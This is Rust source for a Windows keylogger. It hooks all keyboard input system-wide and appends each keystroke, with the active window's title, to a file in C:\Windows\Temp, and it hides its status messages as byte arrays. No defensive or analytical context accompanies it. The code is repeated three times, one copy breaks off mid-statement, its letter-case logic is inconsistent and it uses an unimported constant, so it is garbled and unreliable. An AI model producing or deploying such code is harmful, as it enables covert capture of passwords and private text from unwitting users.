use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW,
    TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL,
    VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE,
    VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY,
    VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5,
    VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4,
    VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD,
    VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT,
    VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT,
    VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
    WH_KEYBOARD_LL, SetWindowsHookExW,
};

static mut s0: bool = false;
static mut l0: *mut winapi::shared::windef::HWND__ = null_mut();
static mut k0: winapi::shared::windef::HHOOK = null_mut();

fn b2s(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

unsafe extern "system" fn h1(nc: i32, wp: WPARAM, lp: LPARAM) -> LRESULT {
    if nc == HC_ACTION {
        let k = &*(lp as *const KBDLLHOOKSTRUCT);
        if wp == WM_KEYDOWN as usize || wp == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cw = GetForegroundWindow();
            if cw != l0 {
                l0 = cw;
                let mut wt = vec![0u16; 256];
                GetWindowTextW(cw, wt.as_mut_ptr(), 256);
                let tt = String::from_utf16_lossy(&wt);
                let pre = [10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32];
                let suf = [93, 10];
                let mut msg = String::new();
                msg.push_str(&b2s(&pre));
                msg.push_str(&tt.trim_end_matches('\0'));
                msg.push_str(&b2s(&suf));
                l1(&msg);
            }
            let key = match k.vkCode as i32 {
                0x41 => if caps { if s0 { "A" } else { "a" } } else { if s0 { "A" } else { "a" } },
                0x42 => if caps { if s0 { "B" } else { "b" } } else { if s0 { "B" } else { "b" } },
                0x43 => if caps { if s0 { "c" } else { "C" } } else { if s0 { "C" } else { "c" } },
                0x44 => if caps { if s0 { "d" } else { "D" } } else { if s0 { "D" } else { "d" } },
                0x45 => if caps { if s0 { "e" } else { "E" } } else { if s0 { "E" } else { "e" } },
                0x46 => if caps { if s0 { "f" } else { "F" } } else { if s0 { "F" } else { "f" } },
                0x47 => if caps { if s0 { "g" } else { "G" } } else { if s0 { "G" } else { "g" } },
                0x48 => if caps { if s0 { "h" } else { "H" } } else { if s0 { "H" } else { "h" } },
                0x49 => if caps { if s0 { "i" } else { "I" } } else { if s0 { "I" } else { "i" } },
                0x4A => if caps { if s0 { "j" } else { "J" } } else { if s0 { "J" } else { "j" } },
                0x4B => if caps { if s0 { "k" } else { "K" } } else { if s0 { "K" } else { "k" } },
                0x4C => if caps { if s0 { "l" } else { "L" } } else { if s0 { "L" } else { "l" } },
                0x4D => if caps { if s0 { "m" } else { "M" } } else { if s0 { "M" } else { "m" } },
                0x4E => if caps { if s0 { "n" } else { "N" } } else { if s0 { "N" } else { "n" } },
                0x4F => if caps { if s0 { "o" } else { "O" } } else { if s0 { "O" } else { "o" } },
                0x50 => if caps { if s0 { "p" } else { "P" } } else { if s0 { "P" } else { "p" } },
                0x51 => if caps { if s0 { "q" } else { "Q" } } else { if s0 { "Q" } else { "q" } },
                0x52 => if caps { if s0 { "r" } else { "R" } } else { if s0 { "R" } else { "r" } },
                0x53 => if caps { if s0 { "s" } else { "S" } } else { if s0 { "S" } else { "s" } },
                0x54 => if caps { if s0 { "t" } else { "T" } } else { if s0 { "T" } else { "t" } },
                0x55 => if caps { if s0 { "u" } else { "U" } } else { if s0 { "U" } else { "u" } },
                0x56 => if caps { if s0 { "v" } else { "V" } } else { if s0 { "V" } else { "v" } },
                0x57 => if caps { if s0 { "w" } else { "W" } } else { if s0 { "W" } else { "w" } },
                0x58 => if caps { if s0 { "x" } else { "X" } } else { if s0 { "X" } else { "x" } },
                0x59 => if caps { if s0 { "y" } else { "Y" } } else { if s0 { "Y" } else { "y" } },
                0x5A => if caps { if s0 { "z" } else { "Z" } } else { if s0 { "Z" } else { "z" } },
                VK_SLEEP => "[SLEEP]",
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => "[F1]",
                0x71 => "[F2]",
                0x72 => "[F3]",
                0x73 => "[F4]",
                0x74 => "[F5]",
                0x75 => "[F6]",
                0x76 => "[F7]",
                0x77 => "[F8]",
                0x78 => "[F9]",
                0x79 => "[F10]",
                0x7A => "[F11]",
                0x7B => "[F12]",
                0x7C => "[F13]",
                0x7D => "[F14]",
                0x7E => "[F15]",
                0x7F => "[F16]",
                0x80 => "[F17]",
                0x81 => "[F18]",
                0x82 => "[F19]",
                0x83 => "[F20]",
                0x84 => "[F21]",
                0x85 => "[F22]",
                0x86 => "[F23]",
                0x87 => "[F24]",
                VK_NUMLOCK => "[NUM-LOCK]",
                VK_SCROLL => "[SCROLL-LOCK]",
                VK_BACK => "[BACK]",
                VK_TAB => "[TAB]",
                VK_CLEAR => "[CLEAR]",
                VK_RETURN => "[ENTER]",
                VK_SHIFT => "[SHIFT]",
                VK_CONTROL => "[CTRL]",
                VK_MENU => "[ALT]",
                VK_PAUSE => "[PAUSE]",
                VK_CAPITAL => "[CAP-LOCK]",
                VK_ESCAPE => "[ESC]",
                VK_SPACE => "[SPACE]",
                VK_PRIOR => "[PAGEUP]",
                VK_NEXT => "[PAGEDOWN]",
                VK_END => "[END]",
                VK_HOME => "[HOME]",
                VK_LEFT => "[LEFT]",
                VK_UP => "[UP]",
                VK_RIGHT => "[RIGHT]",
                VK_DOWN => "[DOWN]",
                VK_SELECT => "[SELECT]",
                VK_PRINT => "[PRINT]",
                VK_SNAPSHOT => "[PRTSCRN]",
                VK_INSERT => "[INS]",
                VK_DELETE => "[DEL]",
                VK_HELP => "[HELP]",
                0x30 => if s0 { "!" } else { "1" },
                0x31 => if s0 { "@" } else { "2" },
                0x32 => if s0 { "#" } else { "3" },
                0x33 => if s0 { "$" } else { "4" },
                0x34 => if s0 { "%" } else { "5" },
                0x35 => if s0 { "^" } else { "6" },
                0x36 => if s0 { "&" } else { "7" },
                0x37 => if s0 { "*" } else { "8" },
                0x38 => if s0 { "(" } else { "9" },
                0x39 => if s0 { ")" } else { "0" },
                VK_LWIN => "[WIN]",
                VK_RWIN => "[WIN]",
                VK_LSHIFT => "[SHIFT]",
                VK_RSHIFT => "[SHIFT]",
                VK_LCONTROL => "[CTRL]",
                VK_RCONTROL => "[CTRL]",
                VK_OEM_1 => if s0 { ":" } else { ";" },
                VK_OEM_PLUS => if s0 { "+" } else { "=" },
                VK_OEM_COMMA => if s0 { "<" } else { "," },
                VK_OEM_MINUS => if s0 { "_" } else { "-" },
                VK_OEM_PERIOD => if s0 { ">" } else { "." },
                VK_OEM_2 => if s0 { "?" } else { "/" },
                VK_OEM_3 => if s0 { "~" } else { "`" },
                VK_OEM_4 => if s0 { "{" } else { "[" },
                VK_OEM_5 => if s0 { "\\" } else { "|" },
                VK_OEM_6 => if s0 { "}" } else { "]" },
                VK_OEM_7 => if s0 { "\"" } else { "'" },
                VK_PLAY => "[PLAY]",
                VK_ZOOM => "[ZOOM]",
                VK_OEM_CLEAR => "[CLEAR]",
                VK_CANCEL => "[CTRL-C]",
                _ => "[UNKNOWN]",
            };
            l1(key);
        }
        if wp == WM_KEYUP as usize && (k.vkCode == VK_LSHIFT as u32 || k.vkCode == VK_RSHIFT as u32) {
            s0 = false;
        }
        if wp == WM_KEYDOWN as usize && (k.vkCode == VK_LSHIFT as u32 || k.vkCode == VK_RSHIFT as u32) {
            s0 = true;
        }
        let _dummy = 0u8;
        let _ = _dummy;
    }
    CallNextHookEx(k0, nc, wp, lp)
}

fn l1(cnt: &str) {
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt") {
        let _ = writeln!(f, "{}", cnt);
    }
}

unsafe fn u1() {
    UnhookWindowsHookEx(k0);
}

fn main() {
    unsafe {
        let msg1 = [91,42,93,32,76,111,103,103,101,114,32,115,116,97,114,116,101,100];
        println!("{}", b2s(&msg1));
        let h = GetModuleHandleW(null_mut());
        if h.is_null() {
            let m = [70,97,105,108,101,100,32,116,111,32,103,101,116,32,109,111,100,117,108,101,32,104,97,110,100,108,101];
            println!("{}", b2s(&m));
            return;
        }
        k0 = SetWindowsHookExW(WH_KEYBOARD_LL, Some(h1), h, 0);
        if k0.is_null() {
            let m2 = [70,97,105,108,101,100,32,116,111,32,115,101,116,32,104,111,111,107];
            println!("{}", b2s(&m2));
            return;
        }
        let msg2 = [91,42,93,32,75,101,121,67,97,112,116,117,114,101,32,115,116,97,114,116,101,100,32,104,97,110,100,108,101,114,32,115,101,116];
        println!("{}", b2s(&msg2));
        let mut msg = std::mem::zeroed
use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW,
    TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL,
    VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE,
    VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY,
    VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5,
    VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4,
    VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD,
    VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT,
    VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT,
    VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
    WH_KEYBOARD_LL, SetWindowsHookExW,
};

static mut s0: bool = false;
static mut l0: *mut winapi::shared::windef::HWND__ = null_mut();
static mut k0: winapi::shared::windef::HHOOK = null_mut();

fn b2s(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

unsafe extern "system" fn h1(nc: i32, wp: WPARAM, lp: LPARAM) -> LRESULT {
    if nc == HC_ACTION {
        let k = &*(lp as *const KBDLLHOOKSTRUCT);
        if wp == WM_KEYDOWN as usize || wp == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cw = GetForegroundWindow();
            if cw != l0 {
                l0 = cw;
                let mut wt = vec![0u16; 256];
                GetWindowTextW(cw, wt.as_mut_ptr(), 256);
                let tt = String::from_utf16_lossy(&wt);
                let pre = [10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32];
                let suf = [93, 10];
                let mut msg = String::new();
                msg.push_str(&b2s(&pre));
                msg.push_str(&tt.trim_end_matches('\0'));
                msg.push_str(&b2s(&suf));
                l1(&msg);
            }
            let key = match k.vkCode as i32 {
                0x41 => if caps { if s0 { "A" } else { "a" } } else { if s0 { "A" } else { "a" } },
                0x42 => if caps { if s0 { "B" } else { "b" } } else { if s0 { "B" } else { "b" } },
                0x43 => if caps { if s0 { "c" } else { "C" } } else { if s0 { "C" } else { "c" } },
                0x44 => if caps { if s0 { "d" } else { "D" } } else { if s0 { "D" } else { "d" } },
                0x45 => if caps { if s0 { "e" } else { "E" } } else { if s0 { "E" } else { "e" } },
                0x46 => if caps { if s0 { "f" } else { "F" } } else { if s0 { "F" } else { "f" } },
                0x47 => if caps { if s0 { "g" } else { "G" } } else { if s0 { "G" } else { "g" } },
                0x48 => if caps { if s0 { "h" } else { "H" } } else { if s0 { "H" } else { "h" } },
                0x49 => if caps { if s0 { "i" } else { "I" } } else { if s0 { "I" } else { "i" } },
                0x4A => if caps { if s0 { "j" } else { "J" } } else { if s0 { "J" } else { "j" } },
                0x4B => if caps { if s0 { "k" } else { "K" } } else { if s0 { "K" } else { "k" } },
                0x4C => if caps { if s0 { "l" } else { "L" } } else { if s0 { "L" } else { "l" } },
                0x4D => if caps { if s0 { "m" } else { "M" } } else { if s0 { "M" } else { "m" } },
                0x4E => if caps { if s0 { "n" } else { "N" } } else { if s0 { "N" } else { "n" } },
                0x4F => if caps { if s0 { "o" } else { "O" } } else { if s0 { "O" } else { "o" } },
                0x50 => if caps { if s0 { "p" } else { "P" } } else { if s0 { "P" } else { "p" } },
                0x51 => if caps { if s0 { "q" } else { "Q" } } else { if s0 { "Q" } else { "q" } },
                0x52 => if caps { if s0 { "r" } else { "R" } } else { if s0 { "R" } else { "r" } },
                0x53 => if caps { if s0 { "s" } else { "S" } } else { if s0 { "S" } else { "s" } },
                0x54 => if caps { if s0 { "t" } else { "T" } } else { if s0 { "T" } else { "t" } },
                0x55 => if caps { if s0 { "u" } else { "U" } } else { if s0 { "U" } else { "u" } },
                0x56 => if caps { if s0 { "v" } else { "V" } } else { if s0 { "V" } else { "v" } },
                0x57 => if caps { if s0 { "w" } else { "W" } } else { if s0 { "W" } else { "w" } },
                0x58 => if caps { if s0 { "x" } else { "X" } } else { if s0 { "X" } else { "x" } },
                0x59 => if caps { if s0 { "y" } else { "Y" } } else { if s0 { "Y" } else { "y" } },
                0x5A => if caps { if s0 { "z" } else { "Z" } } else { if s0 { "Z" } else { "z" } },
                VK_SLEEP => "[SLEEP]",
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => "[F1]",
                0x71 => "[F2]",
                0x72 => "[F3]",
                0x73 => "[F4]",
                0x74 => "[F5]",
                0x75 => "[F6]",
                0x76 => "[F7]",
                0x77 => "[F8]",
                0x78 => "[F9]",
                0x79 => "[F10]",
                0x7A => "[F11]",
                0x7B => "[F12]",
                0x7C => "[F13]",
                0x7D => "[F14]",
                0x7E => "[F15]",
                0x7F => "[F16]",
                0x80 => "[F17]",
                0x81 => "[F18]",
                0x82 => "[F19]",
                0x83 => "[F20]",
                0x84 => "[F21]",
                0x85 => "[F22]",
                0x86 => "[F23]",
                0x87 => "[F24]",
                VK_NUMLOCK => "[NUM-LOCK]",
                VK_SCROLL => "[SCROLL-LOCK]",
                VK_BACK => "[BACK]",
                VK_TAB => "[TAB]",
                VK_CLEAR => "[CLEAR]",
                VK_RETURN => "[ENTER]",
                VK_SHIFT => "[SHIFT]",
                VK_CONTROL => "[CTRL]",
                VK_MENU => "[ALT]",
                VK_PAUSE => "[PAUSE]",
                VK_CAPITAL => "[CAP-LOCK]",
                VK_ESCAPE => "[ESC]",
                VK_SPACE => "[SPACE]",
                VK_PRIOR => "[PAGEUP]",
                VK_NEXT => "[PAGEDOWN]",
                VK_END => "[END]",
                VK_HOME => "[HOME]",
                VK_LEFT => "[LEFT]",
                VK_UP => "[UP]",
                VK_RIGHT => "[RIGHT]",
                VK_DOWN => "[DOWN]",
                VK_SELECT => "[SELECT]",
                VK_PRINT => "[PRINT]",
                VK_SNAPSHOT => "[PRTSCRN]",
                VK_INSERT => "[INS]",
                VK_DELETE => "[DEL]",
                VK_HELP => "[HELP]",
                0x30 => if s0 { "!" } else { "1" },
                0x31 => if s0 { "@" } else { "2" },
                0x32 => if s0 { "#" } else { "3" },
                0x33 => if s0 { "$" } else { "4" },
                0x34 => if s0 { "%" } else { "5" },
                0x35 => if s0 { "^" } else { "6" },
                0x36 => if s0 { "&" } else { "7" },
                0x37 => if s0 { "*" } else { "8" },
                0x38 => if s0 { "(" } else { "9" },
                0x39 => if s0 { ")" } else { "0" },
                VK_LWIN => "[WIN]",
                VK_RWIN => "[WIN]",
                VK_LSHIFT => "[SHIFT]",
                VK_RSHIFT => "[SHIFT]",
                VK_LCONTROL => "[CTRL]",
                VK_RCONTROL => "[CTRL]",
                VK_OEM_1 => if s0 { ":" } else { ";" },
                VK_OEM_PLUS => if s0 { "+" } else { "=" },
                VK_OEM_COMMA => if s0 { "<" } else { "," },
                VK_OEM_MINUS => if s0 { "_" } else { "-" },
                VK_OEM_PERIOD => if s0 { ">" } else { "." },
                VK_OEM_2 => if s0 { "?" } else { "/" },
                VK_OEM_3 => if s0 { "~" } else { "`" },
                VK_OEM_4 => if s0 { "{" } else { "[" },
                VK_OEM_5 => if s0 { "\\" } else { "|" },
                VK_OEM_6 => if s0 { "}" } else { "]" },
                VK_OEM_7 => if s0 { "\"" } else { "'" },
                VK_PLAY => "[PLAY]",
                VK_ZOOM => "[ZOOM]",
                VK_OEM_CLEAR => "[CLEAR]",
                VK_CANCEL => "[CTRL-C]",
                _ => "[UNKNOWN]",
            };
            l1(key);
        }
        if wp == WM_KEYUP as usize && (k.vkCode == VK_LSHIFT as u32 || k.vkCode == VK_RSHIFT as u32) {
            s0 = false;
        }
        if wp == WM_KEYDOWN as usize && (k.vkCode == VK_LSHIFT as u32 || k.vkCode == VK_RSHIFT as u32) {
            s0 = true;
        }
        let _dummy = 0u8;
        let _ = _dummy;
    }
    CallNextHookEx(k0, nc, wp, lp)
}

fn l1(cnt: &str) {
    if let Ok(mut f) = OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt") {
        let _ = writeln!(f, "{}", cnt);
    }
}

unsafe fn u1() {
    UnhookWindowsHookEx(k0);
}

fn main() {
    unsafe {
        let msg1 = [91,42,93,32,76,111,103,103,101,114,32,115,116,97,114,116,101,100];
        println!("{}", b2s(&msg1));
        let h = GetModuleHandleW(null_mut());
        if h.is_null() {
            let m = [70,97,105,108,101,100,32,116,111,32,103,101,116,32,109,111,100,117,108,101,32,104,97,110,100,108,101];
            println!("{}", b2s(&m));
            return;
        }
        k0 = SetWindowsHookExW(WH_KEYBOARD_LL, Some(h1), h, 0);
        if k0.is_null() {
            let m2 = [70,97,105,108,101,100,32,116,111,32,115,101,116,32,104,111,111,107];
            println!("{}", b2s(&m2));
            return;
        }
        let msg2 = [91,42,93,32,75,101,121,67,97,112,116,117,114,101,32,115,116,97,114,116,101,100,32,104,97,110,100,108,101,114,32,115,101,116];
        println!("{}", b2s(&msg2));
    }
}

use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT,
    MSG, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL,
    VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT,
    VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NUMLOCK,
    VK_NUMPAD0, VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5,
    VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2,
    VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR,
    VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE,
    VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT,
    VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP,
    VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN, WH_KEYBOARD_LL, SetWindowsHookExW,
};

static mut s0: bool = false;
static mut l0: *mut winapi::shared::windef::HWND__ = null_mut();
static mut k0: winapi::shared::windef::HHOOK = null_mut();

fn b2s(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

unsafe extern "system" fn h1(nc: i32, wp: WPARAM, lp: LPARAM) -> LRESULT {
    if nc == HC_ACTION {
        let k = &*(lp as *const KBDLLHOOKSTRUCT);
        if wp == WM_KEYDOWN as usize || wp == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cw = GetForegroundWindow();
            if cw != l0 {
                l0 = cw;
                let mut wt = vec![0u16; 256];
                GetWindowTextW(cw, wt.as_mut_ptr(), 256);
                let tt = String::from_utf16_lossy(&wt);
                let pre = [10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32];
                let suf = [93, 10];
                let mut msg = String::new();
                msg.push_str(&b2s(&pre));
                msg.push_str(&tt.trim_end_matches('\0'));
                msg.push_str(&b2s(&suf));
                l1(&msg);
            }
            let key = match k.vkCode as i32 {
                0x41 => if caps { if s0 { "A" } else { "a" } } else { if s0 { "A" } else { "a" } },
                0x42 => if caps { if s0 { "B" } else { "b" } } else { if s0 { "B" } else { "b" } },
                0x43 => if caps { if s0 { "c" } else { "C" } } else { if s0 { "C" } else { "c" } },
                0x44 => if caps { if s0 { "d" } else { "D" } } else { if s0 { "D" } else { "d" } },
                0x45 => if caps { if s0 { "e" } else { "E" } } else { if s0 { "E" } else { "e" } },
                0x46 => if caps { if s0 { "f" } else { "F" } } else { if s0 { "F" } else { "f" } },
                0x47 => if caps { if s0 { "g" } else { "G" } } else { if s0 { "G" } else { "g" } },
                0x48 => if caps { if s0 { "h" } else { "H" } } else { if s0 { "H" } else { "h" } },
                0x49 => if caps { if s0 { "i" } else { "I" } } else { if s0 { "I" } else { "i" } },
                0x4A => if caps { if s0 { "j" } else { "J" } } else { if s0 { "J" } else { "j" } },
                0x4B => if caps { if s0 { "k" } else { "K" } } else { if s0 { "K" } else { "k" } },
                0x4C => if caps { if s0 { "l" } else { "L" } } else { if s0 { "L" } else { "l" } },
                0x4D => if caps { if s0 { "m" } else { "M" } } else { if s0 { "M" } else { "m" } },
                0x4E => if caps { if s0 { "n" } else { "N" } } else { if s0 { "N" } else { "n" } },
                0x4F => if caps { if s0 { "o" } else { "O" } } else { if s0 { "O" } else { "o" } },
                0x50 => if caps { if s0 { "p" } else { "P" } } else { if s0 { "P" } else { "p" } },
                0x51 => if caps { if s0 { "q" } else { "Q" } } else { if s0 { "Q" } else { "q" } },
                0x52 => if caps { if s0 { "r" } else { "R" } } else { if s0 { "R" } else { "r" } },
                0x53 => if caps { if s0 { "s" } else { "S" } } else { if s0 { "S" } else { "s" } },
                0x54 => if caps { if s0 { "t" } else { "T" } } else { if s0 { "T" } else { "t" } },
                0x55 => if caps { if s0 { "u" } else { "U" } } else { if s0 { "U" } else { "u" } },
                0x56 => if caps { if s0 { "v" } else { "V" } } else { if s0 { "V" } else { "v" } },
                0x57 => if caps { if s0 { "w" } else { "W" } } else { if s0 { "W" } else { "w" } },
                0x58 => if caps { if s0 { "x" } else { "X" } } else { if s0 { "X" } else { "x" } },
                0x59 => if caps { if s0 { "y" } else { "Y" } } else { if s0 { "Y" } else { "y" } },
                0x5A => if caps { if s0 { "z" } else { "Z" } } else { if s0 { "Z" } else { "z" } },
                VK_SLEEP => "[SLEEP]",
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => "[F1]",
                0x71 => "[F2]",
                0x72 => "[F3]",
                0x73 => "[F4]",
                0x74 => "[F5]",
                0x75 => "[F6]",
                0x76 => "[F7]",
                0x77 => "[F8]",
                0x78 => "[F9]",
                0x79 => "[F10]",
                0x7A => "[F11]",
                0x7B => "[F12]",
                0x7C => "[F13]",
                0x7D => "[F14]",
                0x7E => "[F15]",
                0x7F => "[F16]",
                0x80 => "[F17]",
                0x81 => "[F18]",
                0x82 => "[F19]",
                0x83 => "[F20]",
                0x84 => "[F21]",
                0x85 => "[F22]",
                0x86 => "[F23]",
                0x87 => "[F24]",
                VK_NUMLOCK => "[NUM-LOCK]",
                VK_SCROLL => "[SCROLL-LOCK]",
                VK_BACK => "[BACK]",
                VK_TAB => "[TAB]",
                VK_CLEAR => "[CLEAR]",
                VK_RETURN => "[ENTER]",
                VK_SHIFT => "[SHIFT]",
                VK_CONTROL => "[CTRL]",
                VK_MENU => "[ALT]",
                VK_PAUSE => "[PAUSE]",
                VK_CAPITAL => "[CAP-LOCK]",
                VK_ESCAPE => "[ESC]",
                VK_SPACE => "[SPACE]",
                VK_PRIOR => "[PAGEUP]",
                VK_NEXT => "[PAGEDOWN]",
                VK_END => "[END]",
                VK_HOME => "[HOME]",
                VK_LEFT => "[LEFT]",
                VK_UP => "[UP]",
                VK_RIGHT => "[RIGHT]",
                VK_DOWN => "[DOWN]",
                VK_SELECT => "[SELECT]",
                VK_PRINT => "[PRINT]",
                VK_SNAPSHOT => "[PRTSCRN]",
                VK_INSERT => "[INS]",
                VK_DELETE => "[DEL]",
                VK_HELP => "[HELP]",
                0x30 => if s0 { "!" } else { "1" },
                0x31 => if s0 { "@" } else { "2" },
                0x32 => if s0 { "#" } else { "3" },
                0x33 => if s0 { "$" } else { "4" },
                0x34 => if s0 { "%" } else { "5" },
                0x35 => if s0 { "^" } else { "6" },
                0x36 => if s0 { "&" } else { "7" },
                0x37 => if s0 { "*" } else { "8" },
                0x38 => if s0 { "(" } else { "9" },
                0x39 => if s0 { ")" } else { "0" },
                VK_LWIN => "[WIN]",
                VK_RWIN => "[WIN]",
                VK_LSHIFT => "[SHIFT]",
                VK_RSHIFT => "[SHIFT]",
                VK_LCONTROL => "[CTRL]",
                VK_RCONTROL => "[CTRL]",
                VK_OEM_1 => if s0 { ":" } else { ";" },
                VK_OEM_PLUS => if s0 { "+" } else { "=" },
                VK_OEM_COMMA => if s0 { "<" } else { "," },
                VK_OEM_MINUS => if s0 { "_" } else { "-" },
                VK_OEM_PERIOD => if s0 { ">" } else { "." },
                VK_OEM_2 => if s0 { "?" } else { "/" },
                VK_OEM_3 => if s0 { "~" } else { "`" },
                VK_OEM_4 => if s0 { "{" } else { "[" },
                VK_OEM_5 => if s0 { "\\" } else { "|" },
                VK_OEM_6 => if s0 { "}" } else { "]" },
                VK_OEM_7 => if s0 { "\"" } else { "'" },
                VK_PLAY => "[PLAY]",
                VK_ZOOM => "[ZOOM]",
                VK_OEM_CLEAR => "[CLEAR]",
                VK_CANCEL => "[CTRL-C]",
                _ => "[UNKNOWN]",
            };
            l1(key);
        }
        if wp == WM_KEYUP as usize && (k.vkCode == VK_LSHIFT as u32 || k.vkCode == VK_RSHIFT as u32) {
            s0 = false;
        }
        if wp == WM_KEYDOWN as usize && (k.vkCode == VK_LSHIFT as u32 || k.vkCode == VK_RSHIFT as u32) {
            s0 = true;
        }
    }
